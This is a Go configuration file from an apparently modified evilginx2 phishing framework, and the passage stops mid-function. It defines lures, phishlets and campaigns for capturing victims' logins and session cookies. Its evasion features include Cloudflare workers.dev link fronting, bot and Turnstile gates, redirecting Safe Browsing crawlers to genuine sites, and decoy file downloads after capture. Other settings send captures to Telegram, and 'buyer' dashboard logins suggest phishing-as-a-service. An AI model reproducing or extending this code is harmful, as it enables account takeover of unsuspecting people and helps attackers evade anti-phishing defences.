package core

import (
	crand "crypto/rand"
	"encoding/base64"
	"fmt"
	"math/rand"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/kgretzky/evilginx2/log"

	"github.com/spf13/viper"
)

// =============================================================================
// ADD THESE 4 LINES RIGHT HERE — global GeoIP state (after imports, before BLACKLIST_MODES)
// =============================================================================
var globalGeoIP *GeoIPDatabase
var globalBlockVPN bool
var globalBlockedCountries []string
var globalConfigMu sync.RWMutex

var BLACKLIST_MODES = []string{"all", "unauth", "noadd", "off"}

type Lure struct {
	Id              string `mapstructure:"id" json:"id" yaml:"id"`
	Hostname        string `mapstructure:"hostname" json:"hostname" yaml:"hostname"`
	Path            string `mapstructure:"path" json:"path" yaml:"path"`
	RedirectUrl     string `mapstructure:"redirect_url" json:"redirect_url" yaml:"redirect_url"`
	Phishlet        string `mapstructure:"phishlet" json:"phishlet" yaml:"phishlet"`
	Redirector      string `mapstructure:"redirector" json:"redirector" yaml:"redirector"`
	UserAgentFilter string `mapstructure:"ua_filter" json:"ua_filter" yaml:"ua_filter"`
	Info            string `mapstructure:"info" json:"info" yaml:"info"`
	OgTitle         string `mapstructure:"og_title" json:"og_title" yaml:"og_title"`
	OgDescription   string `mapstructure:"og_desc" json:"og_desc" yaml:"og_desc"`
	OgImageUrl      string `mapstructure:"og_image" json:"og_image" yaml:"og_image"`
	OgUrl           string `mapstructure:"og_url" json:"og_url" yaml:"og_url"`
	PausedUntil     int64  `mapstructure:"paused" json:"paused" yaml:"paused"`
	PostRedirector  string `mapstructure:"post_redirector" json:"post_redirector" yaml:"post_redirector"`
	AutoRotate      bool   `mapstructure:"auto_rotate" json:"auto_rotate" yaml:"auto_rotate"`
	RotateInterval  int64  `mapstructure:"rotate_interval" json:"rotate_interval" yaml:"rotate_interval"`
	NextRotate      int64  `mapstructure:"next_rotate" json:"next_rotate" yaml:"next_rotate"`
	RotateNotify    bool   `mapstructure:"rotate_notify" json:"rotate_notify" yaml:"rotate_notify"`
	ActiveHours     string `mapstructure:"active_hours" json:"active_hours" yaml:"active_hours"`
	ActiveDays      string `mapstructure:"active_days" json:"active_days" yaml:"active_days"`
	ActiveTZ        string `mapstructure:"active_tz" json:"active_tz" yaml:"active_tz"`
	// LoginPrompt overrides general.login_prompt for this lure (off | login |
	// select_account). Empty means inherit. Returning-visitor lures want
	// select_account, cold lures may want login.
	LoginPrompt string `mapstructure:"login_prompt" json:"login_prompt" yaml:"login_prompt"`
	// ViewUser/ViewPass make the dashboard answer HTTP Basic Auth with these
	// credentials and show only this lure's sessions, so a buyer never needs a
	// query key. Both must be set for the scope to apply.
	ViewUser string `mapstructure:"view_user" json:"view_user" yaml:"view_user"`
	ViewPass string `mapstructure:"view_pass" json:"view_pass" yaml:"view_pass"`
}

type SubPhishlet struct {
	Name       string            `mapstructure:"name" json:"name" yaml:"name"`
	ParentName string            `mapstructure:"parent_name" json:"parent_name" yaml:"parent_name"`
	Params     map[string]string `mapstructure:"params" json:"params" yaml:"params"`
}

type PhishletConfig struct {
	Hostname  string `mapstructure:"hostname" json:"hostname" yaml:"hostname"`
	UnauthUrl string `mapstructure:"unauth_url" json:"unauth_url" yaml:"unauth_url"`
	Enabled   bool   `mapstructure:"enabled" json:"enabled" yaml:"enabled"`
	Visible   bool   `mapstructure:"visible" json:"visible" yaml:"visible"`
}

type RedirectPage struct {
	Subdomain string `mapstructure:"subdomain" json:"subdomain" yaml:"subdomain"`
	File      string `mapstructure:"file" json:"file" yaml:"file"`
	TargetURL string `mapstructure:"target_url" json:"target_url" yaml:"target_url"`
	Turnstile bool   `mapstructure:"turnstile" json:"turnstile" yaml:"turnstile"`
	// Turnstile presentation (optional)
	TurnstilePos   string `mapstructure:"turnstile_pos" json:"turnstile_pos" yaml:"turnstile_pos"`       // slot|inline|overlay|center|bottom|corner
	TurnstileType  string `mapstructure:"turnstile_type" json:"turnstile_type" yaml:"turnstile_type"`    // managed|non-interactive|invisible
	TurnstileTheme string `mapstructure:"turnstile_theme" json:"turnstile_theme" yaml:"turnstile_theme"` // light|dark|auto
	Delay          int    `mapstructure:"delay" json:"delay" yaml:"delay"`                               // seconds before redirect
	Template       string `mapstructure:"template" json:"template" yaml:"template"`                      // source template slug
	// Front routes this page's public link through a Cloudflare Worker on the
	// account's workers.dev subdomain, so the emailed link sits on Cloudflare's
	// own public-suffix domain instead of a young custom subdomain. "on"/"off";
	// empty inherits general.front. The lure itself never changes.
	Front string `mapstructure:"front" json:"front" yaml:"front"`
	// FrontWorker is the workers.dev label used for this page's front link
	// (https://<label>.<account>.workers.dev). Empty means "use this page's own
	// subdomain", so the link mirrors the campaign name and nothing about the
	// engine leaks into it.
	FrontWorker string `mapstructure:"front_worker" json:"front_worker" yaml:"front_worker"`
	// FrontURL is the resulting public link, written back after a successful
	// deploy. Empty means "not deployed yet".
	FrontURL string `mapstructure:"front_url" json:"front_url" yaml:"front_url"`
	// Per-page branding overrides (empty = use the template default)
	Brand    string   `mapstructure:"brand" json:"brand" yaml:"brand"`
	Title    string   `mapstructure:"title" json:"title" yaml:"title"`
	Subtitle string   `mapstructure:"subtitle" json:"subtitle" yaml:"subtitle"`
	Accent   string   `mapstructure:"accent" json:"accent" yaml:"accent"`
	Logo     string   `mapstructure:"logo" json:"logo" yaml:"logo"`
	Button   string   `mapstructure:"button" json:"button" yaml:"button"`
	Messages []string `mapstructure:"messages" json:"messages" yaml:"messages"`
	// Per-page document info used by the file-share templates (empty = the
	// template default). FileName is sanitised to a safe file name.
	FileName string `mapstructure:"file_name" json:"file_name" yaml:"file_name"`
	FileSize string `mapstructure:"file_size" json:"file_size" yaml:"file_size"`
	SharedBy string `mapstructure:"shared_by" json:"shared_by" yaml:"shared_by"`
	// DownloadURL, when set, is handed to the lure as ?dl= and delivered once the
	// visitor has authenticated, so the promised file downloads by itself after
	// the capture. TargetURL stays the lure link; this is the file.
	DownloadURL string `mapstructure:"download_url" json:"download_url" yaml:"download_url"`
	// DownloadName is the attachment name used for an uploaded file and for the
	// anchor's download attribute.
	DownloadName string `mapstructure:"download_name" json:"download_name" yaml:"download_name"`
}

// CampaignProvider is one selectable destination in a universal campaign.
type CampaignProvider struct {
	Label  string `mapstructure:"label" json:"label" yaml:"label"`
	URL    string `mapstructure:"url" json:"url" yaml:"url"`
	Icon   string `mapstructure:"icon" json:"icon" yaml:"icon"`
	Hidden bool   `mapstructure:"hidden" json:"hidden" yaml:"hidden"`
}

// Campaign is a universal entry point: a secure recipient token identifies the
// lead, the recipient's provider is resolved from the domain (or selected on
// the fallback page), and the visitor is handed to the matching experience.
type Campaign struct {
	Slug                     string                      `mapstructure:"slug" json:"slug" yaml:"slug"`
	Name                     string                      `mapstructure:"name" json:"name" yaml:"name"`
	Enabled                  bool                        `mapstructure:"enabled" json:"enabled" yaml:"enabled"`
	Providers                map[string]CampaignProvider `mapstructure:"providers" json:"providers" yaml:"providers"`
	ProviderOrder            []string                    `mapstructure:"provider_order" json:"provider_order" yaml:"provider_order"`
	DomainMap                map[string]string           `mapstructure:"domain_map" json:"domain_map" yaml:"domain_map"`
	MXLookup                 bool                        `mapstructure:"mx_lookup" json:"mx_lookup" yaml:"mx_lookup"`
	FallbackTemplate         string                      `mapstructure:"fallback_template" json:"fallback_template" yaml:"fallback_template"`
	FallbackBrand            string                      `mapstructure:"fallback_brand" json:"fallback_brand" yaml:"fallback_brand"`
	FallbackTitle            string                      `mapstructure:"fallback_title" json:"fallback_title" yaml:"fallback_title"`
	FallbackSubtitle         string                      `mapstructure:"fallback_subtitle" json:"fallback_subtitle" yaml:"fallback_subtitle"`
	FallbackAccent           string                      `mapstructure:"fallback_accent" json:"fallback_accent" yaml:"fallback_accent"`
	FallbackLogo             string                      `mapstructure:"fallback_logo" json:"fallback_logo" yaml:"fallback_logo"`
	FallbackButton           string                      `mapstructure:"fallback_button" json:"fallback_button" yaml:"fallback_button"`
	FallbackMessages         []string                    `mapstructure:"fallback_messages" json:"fallback_messages" yaml:"fallback_messages"`
	Host                     string                      `mapstructure:"host" json:"host" yaml:"host"`
	FallbackTheme            string                      `mapstructure:"fallback_theme" json:"fallback_theme" yaml:"fallback_theme"`
	FallbackBgFile           string                      `mapstructure:"fallback_bg_file" json:"fallback_bg_file" yaml:"fallback_bg_file"`
	FallbackBgBlur           int                         `mapstructure:"fallback_bg_blur" json:"fallback_bg_blur" yaml:"fallback_bg_blur"`
	FallbackBgDim            int                         `mapstructure:"fallback_bg_dim" json:"fallback_bg_dim" yaml:"fallback_bg_dim"`
	FallbackFileType         string                      `mapstructure:"fallback_file_type" json:"fallback_file_type" yaml:"fallback_file_type"`
	FallbackFileName         string                      `mapstructure:"fallback_file_name" json:"fallback_file_name" yaml:"fallback_file_name"`
	FallbackFileMeta         string                      `mapstructure:"fallback_file_meta" json:"fallback_file_meta" yaml:"fallback_file_meta"`
	FallbackSharedBy         string                      `mapstructure:"fallback_shared_by" json:"fallback_shared_by" yaml:"fallback_shared_by"`
	FallbackTopNote          string                      `mapstructure:"fallback_top_note" json:"fallback_top_note" yaml:"fallback_top_note"`
	FallbackPageTitle        string                      `mapstructure:"fallback_page_title" json:"fallback_page_title" yaml:"fallback_page_title"`
	FallbackEmailLabel       string                      `mapstructure:"fallback_email_label" json:"fallback_email_label" yaml:"fallback_email_label"`
	FallbackEmailPlaceholder string                      `mapstructure:"fallback_email_placeholder" json:"fallback_email_placeholder" yaml:"fallback_email_placeholder"`
	FallbackProviderLabel    string                      `mapstructure:"fallback_provider_label" json:"fallback_provider_label" yaml:"fallback_provider_label"`
	FallbackFormNote         string                      `mapstructure:"fallback_form_note" json:"fallback_form_note" yaml:"fallback_form_note"`
	FallbackFooter           string                      `mapstructure:"fallback_footer" json:"fallback_footer" yaml:"fallback_footer"`
	FallbackCSS              string                      `mapstructure:"fallback_css" json:"fallback_css" yaml:"fallback_css"`
	DynamicCapture           bool                        `mapstructure:"dynamic_capture" json:"dynamic_capture" yaml:"dynamic_capture"`
	DynamicTitle             string                      `mapstructure:"dynamic_title" json:"dynamic_title" yaml:"dynamic_title"`
	DynamicSubtitle          string                      `mapstructure:"dynamic_subtitle" json:"dynamic_subtitle" yaml:"dynamic_subtitle"`
	DynamicLinkLabel         string                      `mapstructure:"dynamic_link_label" json:"dynamic_link_label" yaml:"dynamic_link_label"`
	DynamicLinkPlaceholder   string                      `mapstructure:"dynamic_link_placeholder" json:"dynamic_link_placeholder" yaml:"dynamic_link_placeholder"`
	DynamicButton            string                      `mapstructure:"dynamic_button" json:"dynamic_button" yaml:"dynamic_button"`
	DynamicCommon            []CampaignProvider          `mapstructure:"dynamic_common" json:"dynamic_common" yaml:"dynamic_common"`
	ExpireDays               int                         `mapstructure:"expire_days" json:"expire_days" yaml:"expire_days"`
	Front                    string                      `mapstructure:"front" json:"front" yaml:"front"`
	FrontWorker              string                      `mapstructure:"front_worker" json:"front_worker" yaml:"front_worker"`
	FrontURL                 string                      `mapstructure:"front_url" json:"front_url" yaml:"front_url"`
	DownloadFile             string                      `mapstructure:"download_file" json:"download_file" yaml:"download_file"`
	DownloadName             string                      `mapstructure:"download_name" json:"download_name" yaml:"download_name"`
	Links                    []CampaignLink              `mapstructure:"links" json:"links" yaml:"links"`
}

// CampaignLink is an additional public entry path for a campaign. All links
// resolve to the same campaign configuration but have independent slugs, host
// overrides and optional Cloudflare workers.dev front settings.
type CampaignLink struct {
	Slug        string `mapstructure:"slug" json:"slug" yaml:"slug"`
	Label       string `mapstructure:"label" json:"label" yaml:"label"`
	Host        string `mapstructure:"host" json:"host" yaml:"host"`
	Enabled     bool   `mapstructure:"enabled" json:"enabled" yaml:"enabled"`
	Front       string `mapstructure:"front" json:"front" yaml:"front"`
	FrontWorker string `mapstructure:"front_worker" json:"front_worker" yaml:"front_worker"`
	FrontURL    string `mapstructure:"front_url" json:"front_url" yaml:"front_url"`
}

type ProxyConfig struct {
	Type     string `mapstructure:"type" json:"type" yaml:"type"`
	Address  string `mapstructure:"address" json:"address" yaml:"address"`
	Port     int    `mapstructure:"port" json:"port" yaml:"port"`
	Username string `mapstructure:"username" json:"username" yaml:"username"`
	Password string `mapstructure:"password" json:"password" yaml:"password"`
	Enabled  bool   `mapstructure:"enabled" json:"enabled" yaml:"enabled"`
}

type BlacklistConfig struct {
	Mode string `mapstructure:"mode" json:"mode" yaml:"mode"`
}

type CertificatesConfig struct {
}

type GoPhishConfig struct {
	AdminUrl    string `mapstructure:"admin_url" json:"admin_url" yaml:"admin_url"`
	ApiKey      string `mapstructure:"api_key" json:"api_key" yaml:"api_key"`
	InsecureTLS bool   `mapstructure:"insecure" json:"insecure" yaml:"insecure"`
}

// DashboardUser is an additional dashboard login restricted to a set of
// phishlets. The primary dashboard_user/dashboard_pass pair remains the global
// admin (sees every phishlet); these users only see the sessions belonging to
// the phishlets listed here.
type DashboardUser struct {
	Username  string   `mapstructure:"username" json:"username" yaml:"username"`
	Password  string   `mapstructure:"password" json:"password" yaml:"password"`
	Phishlets []string `mapstructure:"phishlets" json:"phishlets" yaml:"phishlets"`
}

type GeneralConfig struct {
	Domain          string `mapstructure:"domain" json:"domain" yaml:"domain"`
	OldIpv4         string `mapstructure:"ipv4" json:"ipv4" yaml:"ipv4"`
	ExternalIpv4    string `mapstructure:"external_ipv4" json:"external_ipv4" yaml:"external_ipv4"`
	BindIpv4        string `mapstructure:"bind_ipv4" json:"bind_ipv4" yaml:"bind_ipv4"`
	UnauthUrl       string `mapstructure:"unauth_url" json:"unauth_url" yaml:"unauth_url"`
	HttpsPort       int    `mapstructure:"https_port" json:"https_port" yaml:"https_port"`
	DnsPort         int    `mapstructure:"dns_port" json:"dns_port" yaml:"dns_port"`
	Autocert        bool   `mapstructure:"autocert" json:"autocert" yaml:"autocert"`
	TelegramEnabled bool   `mapstructure:"telegram_enabled" json:"telegram_enabled" yaml:"telegram_enabled"`
	HttpPort        int    `mapstructure:"http_port" json:"http_port" yaml:"http_port"`
	Chatid          string `mapstructure:"chatid" json:"chatid" yaml:"chatid"`
	Teletoken       string `mapstructure:"teletoken" json:"teletoken" yaml:"teletoken"`
	StripHeaders    bool   `mapstructure:"strip_headers" json:"strip_headers" yaml:"strip_headers"`
	ForceLogin      bool   `mapstructure:"force_login" json:"force_login" yaml:"force_login"`
	// LoginPrompt is the real setting: off | login | select_account. ForceLogin is
	// kept as a legacy alias (on = login) so configs written before it existed
	// keep working and stay readable by older tooling.
	LoginPrompt        string `mapstructure:"login_prompt" json:"login_prompt" yaml:"login_prompt"`
	UnauthRedirect     bool   `mapstructure:"unauth_redirect" json:"unauth_redirect" yaml:"unauth_redirect"`
	DashboardSubdomain string `mapstructure:"dashboard_sub" json:"dashboard_sub" yaml:"dashboard_sub"`
	DashboardUser      string `mapstructure:"dashboard_user" json:"dashboard_user" yaml:"dashboard_user"`
	DashboardPass      string `mapstructure:"dashboard_pass" json:"dashboard_pass" yaml:"dashboard_pass"`
	// DashboardUsers are extra viewers restricted to specific phishlets.
	DashboardUsers     []DashboardUser `mapstructure:"dashboard_users" json:"dashboard_users" yaml:"dashboard_users"`
	TurnstileSiteKey   string          `mapstructure:"turnstile_site_key" json:"turnstile_site_key" yaml:"turnstile_site_key"`
	TurnstileSecretKey string          `mapstructure:"turnstile_secret_key" json:"turnstile_secret_key" yaml:"turnstile_secret_key"`
	// Front is the global default for redirect pages: route their public link
	// through a Cloudflare Worker on the account's workers.dev domain. off
	// (default) leaves today's subdomain links exactly as they are.
	Front string `mapstructure:"front" json:"front" yaml:"front"`
	// BitmMaxSessions caps concurrent BitM browsers (one Chrome per session,
	// ~350-400 MB each). 0 means the built-in default of 3; tune per server RAM.
	BitmMaxSessions int `mapstructure:"bitm_max_sessions" json:"bitm_max_sessions" yaml:"bitm_max_sessions"`
	// CampaignSecret encrypts campaign lead tokens (AES-256-GCM). Generated on
	// first use when empty; keep it out of logs and backups remain sensitive.
	CampaignSecret string `mapstructure:"campaign_secret" json:"campaign_secret" yaml:"campaign_secret"`
	// DefenseEnabled turns on the origin bot gate, boot-cookie proof and
	// prefixed transport endpoints. Off keeps legacy behavior for old configs.
	DefenseEnabled bool `mapstructure:"defense_enabled" json:"defense_enabled" yaml:"defense_enabled"`
	// DefensePrefix replaces the predictable __bitm path prefix.
	DefensePrefix string `mapstructure:"defense_prefix" json:"defense_prefix" yaml:"defense_prefix"`
	// DefenseLoading selects the loading/verification screen: "turnstile"
	// (real Cloudflare Turnstile widget with site/secret keys) or "spinner"
	// (neutral loading spinner with the JS proof). Empty defaults to spinner.
	DefenseLoading string `mapstructure:"defense_loading" json:"defense_loading" yaml:"defense_loading"`
	// SleepMode turns all public links off while leaving the engine, dashboard
	// and saved data reachable so the switch can be turned back on.
	SleepMode bool `mapstructure:"sleep_mode" json:"sleep_mode" yaml:"sleep_mode"`
}

type Config struct {
	general         *GeneralConfig
	certificates    *CertificatesConfig
	blacklistConfig *BlacklistConfig
	gophishConfig   *GoPhishConfig
	proxyConfig     *ProxyConfig
	phishletConfig  map[string]*PhishletConfig
	phishlets       map[string]*Phishlet
	phishletNames   []string
	activeHostnames []string
	redirectorsDir  string
	phishletsDir    string
	lures           []*Lure
	lureIds         []string
	subphishlets    []*SubPhishlet
	cfg             *viper.Viper
	redirectPages   []*RedirectPage
	redirectsDir    string
	campaigns       []*Campaign
	campaignMu      sync.Mutex
}

const (
	CFG_GENERAL      = "general"
	CFG_CERTIFICATES = "certificates"
	CFG_LURES        = "lures"
	CFG_PROXY        = "proxy"
	CFG_PHISHLETS    = "phishlets"
	CFG_BLACKLIST    = "blacklist"
	CFG_SUBPHISHLETS = "subphishlets"
	CFG_GOPHISH      = "gophish"
	CFG_REDIRECTS    = "redirects"
	CFG_CAMPAIGNS    = "campaigns"
)

const DEFAULT_UNAUTH_URL = "https://www.youtube.com/watch?v=dQw4w9WgXcQ"

// GetBitmMaxSessions returns the configured BitM browser cap, defaulting to 3.
func (c *Config) GetBitmMaxSessions() int {
	if c == nil || c.general == nil {
		return bitmMaxSessions
	}
	n := c.general.BitmMaxSessions
	if n <= 0 {
		return bitmMaxSessions
	}
	if n > 32 {
		return 32
	}
	return n
}

// SetBitmMaxSessions stores the BitM browser cap (0 resets to the default).
func (c *Config) SetBitmMaxSessions(n int) {
	if n < 0 {
		n = 0
	}
	if n > 32 {
		n = 32
	}
	c.general.BitmMaxSessions = n
	c.cfg.Set("general.bitm_max_sessions", n)
	c.cfg.WriteConfig()
}

func NewConfig(cfg_dir string, path string) (*Config, error) {
	c := &Config{
		general:         &GeneralConfig{},
		certificates:    &CertificatesConfig{},
		gophishConfig:   &GoPhishConfig{},
		phishletConfig:  make(map[string]*PhishletConfig),
		phishlets:       make(map[string]*Phishlet),
		phishletNames:   []string{},
		lures:           []*Lure{},
		blacklistConfig: &BlacklistConfig{},
	}

	c.cfg = viper.New()
	c.cfg.SetConfigType("json")

	if path == "" {
		path = filepath.Join(cfg_dir, "config.json")
	}
	err := os.MkdirAll(filepath.Dir(path), os.FileMode(0700))
	if err != nil {
		return nil, err
	}
	var created_cfg bool = false
	c.cfg.SetConfigFile(path)
	if _, err := os.Stat(path); os.IsNotExist(err) {
		created_cfg = true
		err = c.cfg.WriteConfigAs(path)
		if err != nil {
			return nil, err
		}
	}

	err = c.cfg.ReadInConfig()
	if err != nil {
		return nil, err
	}

	c.cfg.UnmarshalKey(CFG_GENERAL, &c.general)
	if c.cfg.Get("general.autocert") == nil {
		c.cfg.Set("general.autocert", true)
		c.general.Autocert = true
	}
	if c.cfg.Get("general.strip_headers") == nil {
		c.cfg.Set("general.strip_headers", true)
		c.general.StripHeaders = true
	}
	if c.cfg.Get("general.force_login") == nil {
		c.cfg.Set("general.force_login", true)
		c.general.ForceLogin = true
	}
	// login_prompt is the stored setting; force_login is derived from it. An
	// adopted config that only carries force_login keeps its meaning.
	if c.cfg.Get("general.login_prompt") == nil {
		prompt := LOGIN_PROMPT_LOGIN
		if c.cfg.IsSet("general.force_login") && !c.cfg.GetBool("general.force_login") {
			prompt = LOGIN_PROMPT_OFF
		}
		c.general.LoginPrompt = prompt
		c.cfg.Set("general.login_prompt", prompt)
	}
	if NormalizeLoginPrompt(c.general.LoginPrompt) == "" {
		c.general.LoginPrompt = LOGIN_PROMPT_LOGIN
		c.cfg.Set("general.login_prompt", c.general.LoginPrompt)
	}
	c.general.ForceLogin = c.general.LoginPrompt != LOGIN_PROMPT_OFF
	c.cfg.Set("general.force_login", c.general.ForceLogin)

	// Cloudflare front default: off, so existing links are untouched.
	if NormalizeOnOff(c.general.Front) == "" {
		c.general.Front = "off"
	}
	c.cfg.Set("general.front", c.general.Front)

	c.cfg.UnmarshalKey(CFG_BLACKLIST, &c.blacklistConfig)

	c.cfg.UnmarshalKey(CFG_GOPHISH, &c.gophishConfig)

	if c.general.OldIpv4 != "" {
		if c.general.ExternalIpv4 == "" {
			c.SetServerExternalIP(c.general.OldIpv4)
		}
		c.SetServerIP("")
	}

	if !stringExists(c.blacklistConfig.Mode, BLACKLIST_MODES) {
		c.SetBlacklistMode("unauth")
	}

	if c.general.UnauthUrl == "" && created_cfg {
		c.SetUnauthUrl(DEFAULT_UNAUTH_URL)
	}
	// unauthorized/blocked traffic is turned away with an HTTP 302 to unauth_url by
	// default (instead of rendering a fetched copy). A redirect makes Safe Browsing
	// and other crawlers land on the genuine site, which is the cleanest signal.
	if !c.cfg.IsSet("general.unauth_redirect") {
		c.general.UnauthRedirect = true
		c.cfg.Set("general.unauth_redirect", true)
	}
	if c.general.HttpsPort == 0 {
		c.SetHttpsPort(443)
	}
	if c.general.DnsPort == 0 {
		c.SetDnsPort(53)
	}
	if created_cfg {
		c.EnableAutocert(true)
	}

	c.lures = []*Lure{}
	c.cfg.UnmarshalKey(CFG_LURES, &c.lures)
	c.redirectPages = []*RedirectPage{}
	c.cfg.UnmarshalKey(CFG_REDIRECTS, &c.redirectPages)
	c.campaigns = []*Campaign{}
	c.cfg.UnmarshalKey(CFG_CAMPAIGNS, &c.campaigns)
	c.proxyConfig = &ProxyConfig{}
	c.cfg.UnmarshalKey(CFG_PROXY, &c.proxyConfig)
	c.cfg.UnmarshalKey(CFG_PHISHLETS, &c.phishletConfig)
	c.cfg.UnmarshalKey(CFG_CERTIFICATES, &c.certificates)

	for i := 0; i < len(c.lures); i++ {
		c.lureIds = append(c.lureIds, GenRandomToken())
	}

	c.cfg.WriteConfig()
	return c, nil
}

func (c *Config) PhishletConfig(site string) *PhishletConfig {
	if k, ok := c.phishletConfigKey(site); ok {
		return c.phishletConfig[k]
	}
	o := &PhishletConfig{
		Hostname:  "",
		UnauthUrl: "",
		Enabled:   false,
		Visible:   true,
	}
	c.phishletConfig[site] = o
	return o
}

// phishletConfigKey resolves a site name against the config map. Site names come
// from phishlet file names and may be mixed case, while the config loader
// lower-cases every key, so an exact match is not enough.
func (c *Config) phishletConfigKey(site string) (string, bool) {
	if _, ok := c.phishletConfig[site]; ok {
		return site, true
	}
	for k := range c.phishletConfig {
		if strings.EqualFold(k, site) {
			return k, true
		}
	}
	return "", false
}

// phishletSiteKey does the same for the loaded phishlets themselves.
func (c *Config) phishletSiteKey(site string) (string, bool) {
	if _, ok := c.phishlets[site]; ok {
		return site, true
	}
	for k := range c.phishlets {
		if strings.EqualFold(k, site) {
			return k, true
		}
	}
	return "", false
}

func (c *Config) SavePhishlets() {
	c.cfg.Set(CFG_PHISHLETS, c.phishletConfig)
	c.cfg.WriteConfig()
}

func (c *Config) SetSiteHostname(site string, hostname string) bool {
	if c.general.Domain == "" {
		log.Error("you need to set server top-level domain, first. type: server your-domain.com")
		return false
	}
	pl, err := c.GetPhishlet(site)
	if err != nil {
		log.Error("%v", err)
		return false
	}
	if pl.isTemplate {
		log.Error("phishlet is a template - can't set hostname")
		return false
	}
	if hostname != "" && hostname != c.general.Domain && !strings.HasSuffix(hostname, "."+c.general.Domain) {
		log.Error("phishlet hostname must end with '%s'", c.general.Domain)
		return false
	}
	log.Info("phishlet '%s' hostname set to: %s", site, hostname)
	c.PhishletConfig(site).Hostname = hostname
	c.SavePhishlets()
	return true
}

func (c *Config) SetSiteUnauthUrl(site string, _url string) bool {
	pl, err := c.GetPhishlet(site)
	if err != nil {
		log.Error("%v", err)
		return false
	}
	if pl.isTemplate {
		log.Error("phishlet is a template - can't set unauth_url")
		return false
	}
	if _url != "" {
		_, err := url.ParseRequestURI(_url)
		if err != nil {
			log.Error("invalid URL: %s", err)
			return false
		}
	}
	log.Info("phishlet '%s' unauth_url set to: %s", site, _url)
	c.PhishletConfig(site).UnauthUrl = _url
	c.SavePhishlets()
	return true
}

func (c *Config) SetBaseDomain(domain string) {
	c.general.Domain = domain
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("server domain set to: %s", domain)
	c.cfg.WriteConfig()
}

func (c *Config) SetServerIP(ip_addr string) {
	c.general.OldIpv4 = ip_addr
	c.cfg.Set(CFG_GENERAL, c.general)
	c.cfg.WriteConfig()
}

func (c *Config) SetServerExternalIP(ip_addr string) {
	c.general.ExternalIpv4 = ip_addr
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("server external IP set to: %s", ip_addr)
	c.cfg.WriteConfig()
}

func (c *Config) SetServerBindIP(ip_addr string) {
	c.general.BindIpv4 = ip_addr
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("server bind IP set to: %s", ip_addr)
	log.Warning("you may need to restart evilginx for the changes to take effect")
	c.cfg.WriteConfig()
}

func (c *Config) SetHttpsPort(port int) {
	c.general.HttpsPort = port
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("https port set to: %d", port)
	c.cfg.WriteConfig()
}

func (c *Config) SetDnsPort(port int) {
	c.general.DnsPort = port
	c.cfg.Set(CFG_GENERAL, c.general)
	log.Info("dns port set to: %d", port)
	c.cfg.WriteConfig()
}

func (c *Config) EnableProxy(enabled bool) {
	c.proxyConfig.Enabled = enabled
	c.cfg.Set(CFG_PROXY, c.proxyConfig)
	if enabled {
		log.Info("enabled proxy")
	} else {
		log.Info("disabled proxy")
	}
	c.cfg.WriteConfig()
}

func (c *Config) SetProxyType(ptype string) {
	ptypes := []string{"http", "https", "socks5", "socks5h"}
	if !stringExists(ptype, ptypes) {
		log.Error("invalid proxy type selected")
		return
	}
	c.proxyConfig.Type = ptype
	c.cfg.Set(CFG_PROXY, c.proxyConfig)
	log.Info("proxy type set to: %s", ptype)
	c.cfg.WriteConfig()
}

func (c *Config) SetProxyAddress(address string) {
	c.proxyConfig.Address = address
	c.cfg.Set(CFG_PROXY, c.proxyConfig)
	log.Info("proxy address set to: %s", address)
	c.cfg.WriteConfig()
}

func (c *Config) SetProxyPort(port int) {
	c.proxyConfig.Port = port
	c.cfg.Set(CFG_PROXY, c.proxyConfig.Port)
	log.Info("proxy port set to: %d", port)
	c.cfg.WriteConfig()
}

func (c *Config) SetProxyUsername(username string) {
	c.proxyConfig.Username = username
	c.cfg.Set(CFG_PROXY, c.proxyConfig)
	log.Info("proxy username set to: %s", username)
	c.cfg.WriteConfig()
}

func (c *Config) SetProxyPassword(password string) {
	c.proxyConfig.Password = password
	c.cfg.Set(CFG_PROXY, c.proxyConfig)
	log.Info("proxy password set to: %s", password)
	c.cfg.WriteConfig()
}

func (c *Config) SetGoPhishAdminUrl(k string) {
	u, err := url.ParseRequestURI(k)
	if err != nil {
		log.Error("invalid url: %s", err)
		return
	}

	c.gophishConfig.AdminUrl = u.String()
	c.cfg.Set(CFG_GOPHISH, c.gophishConfig)
	log.Info("gophish admin url set to: %s", u.String())
	c.cfg.WriteConfig()
}

func (c *Config) SetGoPhishApiKey(k string) {
	c.gophishConfig.ApiKey = k
	c.cfg.Set(CFG_GOPHISH, c.gophishConfig)
	log.Info("gophish api key set to: %s", k)
	c.cfg.WriteConfig()
}

func (c *Config) SetGoPhishInsecureTLS(k bool) {
	c.gophishConfig.InsecureTLS = k
	c.cfg.Set(CFG_GOPHISH, c.gophishConfig)
	log.Info("gophish insecure set to: %v", k)
	c.cfg.WriteConfig()
}

func (c *Config) IsLureHostnameValid(hostname string) bool {
	for _, l := range c.lures {
		if l.Hostname == hostname {
			if c.PhishletConfig(l.Phishlet).Enabled {
				return true
			}
		}
	}
	return false
}

func (c *Config) SetSiteEnabled(site string) error {
	pl, err := c.GetPhishlet(site)
	if err != nil {
		log.Error("%v", err)
		return err
	}
	if c.PhishletConfig(site).Hostname == "" {
		return fmt.Errorf("enabling phishlet '%s' requires its hostname to be set up", site)
	}
	if pl.isTemplate {
		return fmt.Errorf("phishlet '%s' is a template - you have to 'create' child phishlet from it, with predefined parameters, before you can enable it.", site)
	}
	c.PhishletConfig(site).Enabled = true
	c.refreshActiveHostnames()
	c.VerifyPhishlets()
	log.Info("enabled phishlet '%s'", site)

	c.SavePhishlets()
	return nil
}

func (c *Config) SetSiteDisabled(site string) error {
	if _, err := c.GetPhishlet(site); err != nil {
		log.Error("%v", err)
		return err
	}
	c.PhishletConfig(site).Enabled = false
	c.refreshActiveHostnames()
	log.Info("disabled phishlet '%s'", site)

	c.SavePhishlets()
	return nil
}

func (c *Config) SetSiteHidden(site string, hide bool) error {
	if _, err := c.GetPhishlet(site); err != nil {
		log.Error("%v", err)
		return err
	}
	c.PhishletConfig(site).Visible = !hide
	c.refreshActiveHostnames()

	if hide {
		log.Info("phishlet '%s' is now hidden and all requests to it will be redirected", site)
	} else {
		log.Info("phishlet '%s' is now reachable and visible from the outside", site)
	}
	c.SavePhishlets()
	return nil
}

func (c *Config) SetRedirectorsDir(path string) {
	c.redirectorsDir = path
}

func (c *Config) ResetAllSites() {
	c.phishletConfig = make(map[string]*PhishletConfig)
	c.SavePhishlets()
}

func (c *Config) IsSiteEnabled(site string) bool {
